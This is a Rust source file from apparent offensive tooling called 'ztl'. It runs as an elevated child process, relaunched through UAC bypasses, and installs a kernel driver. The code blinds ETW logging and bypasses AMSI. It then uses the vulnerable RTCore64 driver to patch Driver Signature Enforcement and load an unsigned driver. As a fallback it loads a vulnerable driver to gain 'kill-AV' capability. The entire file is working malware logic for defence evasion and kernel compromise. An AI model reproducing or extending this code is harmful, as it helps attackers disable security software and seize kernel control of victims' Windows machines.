//! # CLI Driver Installer — Self-Relaunch Ring-0 Handler
//!
//! When ztl.exe is launched with `--install-driver`, it runs a minimal
//! boot sequence focused solely on kernel driver installation:
//!
//! 1. Load BYOVD (RTCore64) for DSE bypass capability
//! 2. Patch DSE (g_CiEnabled = 0)
//! 3. NtLoadDriver(ZtlDrv) — unsigned, loads because DSE=0
//! 4. Restore DSE
//! 5. Write success marker and exit
//!
//! This is called by the UAC bypass techniques (fodhelper, SilentCleanup, etc.)
//! which relaunch ztl.exe in an elevated context. The parent process polls
//! for the success marker file to know when ring-0 is active.

#![cfg(target_os = "windows")]

use log::{info, warn, error};
use std::path::PathBuf;

/// Marker file location — written on success, read by parent process.
pub fn marker_path() -> PathBuf {
    let mut p = std::env::temp_dir();
    p.push(".ztl_drv_ok");
    p
}

/// Check if a previous --install-driver run succeeded.
pub fn driver_installed_by_child() -> bool {
    marker_path().exists()
}

/// Remove the marker file (after parent has consumed it).
pub fn clear_marker() {
    let _ = std::fs::remove_file(marker_path());
}

/// Run the minimal driver installation sequence.
/// This is called when `--install-driver` is detected in CLI args.
/// Exits the process after completion.
pub async fn run_install_driver() -> ! {
    // Minimal logger setup
    if std::env::var("RUST_LOG").is_err() {
        std::env::set_var("RUST_LOG", "ztl::kernel=debug,ztl=info");
    }
    env_logger::init_from_env(env_logger::Env::new().default_filter_or("info"));

    info!("[install-driver] Starting elevated driver installation...");

    // Step 1: AMSI+ETW blind first
    {
        use crate::stealth::etw_patcher;
        let _ = etw_patcher::patch_etw();
        info!("[install-driver] ETW patched");

        use crate::stealth::amsi_bypass;
        let _ = amsi_bypass::apply_amsi_bypass();
        info!("[install-driver] AMSI bypassed");
    }

    // Step 2: Try direct NtLoadDriver first (we may already be elevated enough)
    {
        use crate::kernel::nt_loader;
        if let Ok(r) = nt_loader::load_ztl_driver().await {
            if r.success {
                info!("[install-driver] ✓ ZtlDriver loaded directly via NtLoadDriver");
                write_success_marker("ntloaddriver_direct");
                std::process::exit(0);
            }
        }
    }

    // Step 3: DSE bypass path — RTCore64 → patch CI.dll → NtLoadDriver
    {
        use crate::kernel::driver_loader;
        match driver_loader::load_with_dse_bypass().await {
            Ok(()) => {
                info!("[install-driver] ✓ ZtlDriver loaded via DSE bypass");
                write_success_marker("dse_bypass");
                std::process::exit(0);
            }
            Err(e) => {
                warn!("[install-driver] DSE bypass failed: {}", e);
            }
        }
    }

    // Step 4: At minimum, load BYOVD for kill-AV capability
    {
        use crate::kernel::driver_loader;
        match driver_loader::silent_load().await {
            Ok(r) if r.success => {
                info!("[install-driver] ✓ BYOVD loaded: {} — kill-AV ready", r.driver_name);
                write_success_marker(&format!("byovd_{}", r.driver_name));
                std::process::exit(0);
            }
            Ok(_) | Err(_) => {
                error!("[install-driver] All driver paths failed");
                write_failure_marker();
                std::process::exit(1);
            }
        }
    }
}

fn write_success_marker(method: &str) {
    let content = format!("ok:{}", method);
    let _ = std::fs::write(marker_path(), content.as_bytes());
}

fn write_failure_marker() {
    let _ = std::fs::write(marker_path(), b"fail");
}

/// Wait for the child process (elevated --install-driver) to finish.
/// Returns true if the child succeeded in loading a driver.
pub async fn wait_for_child_driver(timeout_secs: u64) -> bool {
    let deadline = std::time::Instant::now() + std::time::Duration::from_secs(timeout_secs);
    while std::time::Instant::now() < deadline {
        if marker_path().exists() {
            if let Ok(content) = std::fs::read_to_string(marker_path()) {
                if content.starts_with("ok:") {
                    info!("[parent] Child driver install succeeded: {}", content);
                    clear_marker();
                    return true;
                } else {
                    info!("[parent] Child driver install failed");
                    clear_marker();
                    return false;
                }
            }
        }
        tokio::time::sleep(std::time::Duration::from_millis(500)).await;
    }
    warn!("[parent] Timed out waiting for child driver install ({}s)", timeout_secs);
    false
}
